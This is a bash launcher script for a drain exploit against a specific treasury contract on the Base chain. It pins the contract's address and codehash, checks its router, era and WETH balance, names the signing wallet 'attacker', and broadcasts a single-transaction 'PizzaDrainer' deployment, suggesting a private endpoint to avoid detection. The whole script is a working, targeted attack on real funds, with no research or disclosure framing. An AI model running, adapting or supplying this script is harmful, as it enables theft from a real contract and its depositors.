#!/usr/bin/env bash
set -euo pipefail
cd "$(dirname "$0")"
: "${RPC_URL:?set RPC_URL}"
if [ "${1:-}" != "--broadcast" ] || [ "${CONFIRM_BROADCAST:-}" != "YES" ]; then
  echo "DRY-RUN default: no tx sent. Broadcast requires: CONFIRM_BROADCAST=YES PRIVATE_KEY=... ./submit.sh --broadcast"
  exec ./run.sh
fi
: "${PRIVATE_KEY:?set PRIVATE_KEY in env (never print it)}"
CHAIN=$(cast chain-id --rpc-url "$RPC_URL")
if [ "$CHAIN" != "8453" ]; then echo "ABORT: unsupported chain $CHAIN (need Base 8453)" >&2; exit 3; fi
TREASURY=0x34326eB00bf41db7e98B47AdC0030632F7b9b13C
WETH=0x4200000000000000000000000000000000000006
AH=0x0000000000001fF3684f28c67538d4D072C22734
CODE=$(cast code "$TREASURY" --rpc-url "$RPC_URL")
if [ "${#CODE}" -lt 100 ]; then echo "ABORT: treasury has no code" >&2; exit 4; fi
CODEHASH=$(cast keccak "$CODE")
if [ "${CODEHASH,,}" != "0x0e985f71d691ccd7515eead952e4a565db4cc284245a288fa900ed0cad5a82b3" ]; then
  echo "ABORT: treasury codehash changed: $CODEHASH" >&2; exit 5
fi
ROUTER=$(cast call "$TREASURY" "zeroExRouter()(address)" --rpc-url "$RPC_URL" | head -1)
if [ "${ROUTER,,}" != "${AH,,}" ]; then echo "ABORT: zeroExRouter is $ROUTER not AllowanceHolder" >&2; exit 6; fi
ERA=$(cast call "$TREASURY" "getCurrentEra()(uint256)" --rpc-url "$RPC_URL" | head -1 | awk '{print $1}')
if [ "$ERA" = "1" ]; then echo "ABORT: era==1 (processEra2 reverts)" >&2; exit 7; fi
BAL=$(cast call "$WETH" "balanceOf(address)(uint256)" "$TREASURY" --rpc-url "$RPC_URL" | head -1 | awk '{print $1}')
MIN=$(cast call "$TREASURY" "minProcessWeth()(uint256)" --rpc-url "$RPC_URL" | head -1 | awk '{print $1}')
if [ "$BAL" -lt "$MIN" ]; then echo "ABORT: WETH balance $BAL < minProcessWeth $MIN" >&2; exit 8; fi
if [ "$BAL" -lt "5056722283131410" ]; then echo "ABORT: WETH balance $BAL below pinned expected 5056722283131410" >&2; exit 9; fi
ATTACKER=$(cast wallet address --private-key "$PRIVATE_KEY")
echo "Preflight OK: chain=8453 attacker=$ATTACKER treasury=$TREASURY wethBal=$BAL router=$ROUTER era=$ERA"
echo "Submitting single-tx PizzaDrainer deployment via RPC_URL (use a private/sequencer endpoint if available)."
exec ./run.sh --broadcast
